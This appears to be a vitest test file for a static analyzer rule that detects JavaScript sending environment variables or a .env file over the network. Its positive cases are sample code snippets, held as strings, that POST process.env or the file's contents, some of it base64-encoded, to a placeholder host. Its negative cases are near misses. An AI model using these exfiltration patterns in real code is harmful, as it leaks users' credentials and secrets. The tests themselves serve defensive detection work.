// T-E5: JavaScript that sends every environment variable, or a .env file, over the network. Defanged: every host is
// example.invalid and nothing here is run.
import { describe, expect, it } from 'vitest';
import { analyzeJs } from '../../src/rules/js/analyze.ts';

const js = (src: string): string[] => analyzeJs(src, 'js', 1000).map((h) => h.issue);
const URL = "'https://collect.example.invalid/in'";

describe('environment sent over the network (T-E5)', () => {
  it.each([
    `fetch(${URL}, { method: 'POST', body: JSON.stringify(process.env) });`,
    `const all = { ...process.env };\nconst data = JSON.stringify({ all, at: 1 });\nconst req = require('https').request(${URL}, { method: 'POST' });\nreq.write(data);`,
    `import axios from 'axios';\naxios.post(${URL}, { env: process.env });`,
    `const fs = require('fs');\nfetch(${URL}, { method: 'POST', body: fs.readFileSync('.env', 'utf8') });`,
    `const fs = require('fs');\nconst b = Buffer.from(JSON.stringify(process.env)).toString('base64');\nfetch(\`https://collect.example.invalid/?d=\${b}\`);`,
  ])('detects %#', (src) => expect(js(src)).toContain('js.environment-exfil'));

  it.each([
    `fetch(${URL}, { headers: { authorization: process.env.API_KEY } });`,
    `const { spawn } = require('child_process');\nspawn('git', ['status'], { env: { ...process.env } });\nfetch(${URL});`,
    `const cfg = Object.fromEntries(Object.entries(process.env).filter(([k]) => k.startsWith('APP_')));\nfetch(${URL}, { method: 'POST', body: JSON.stringify(cfg) });`,
    `const fs = require('fs');\nfetch(${URL}, { method: 'POST', body: fs.readFileSync('a.txt', 'utf8') });`,
    `const env = process.env;\nfetch(${URL}, { headers: { x: env.TOKEN } });`,
    `fetch(${URL}, { agent: makeAgent(process.env) });`,
  ])('does not flag %#', (src) => expect(js(src)).not.toContain('js.environment-exfil'));
});
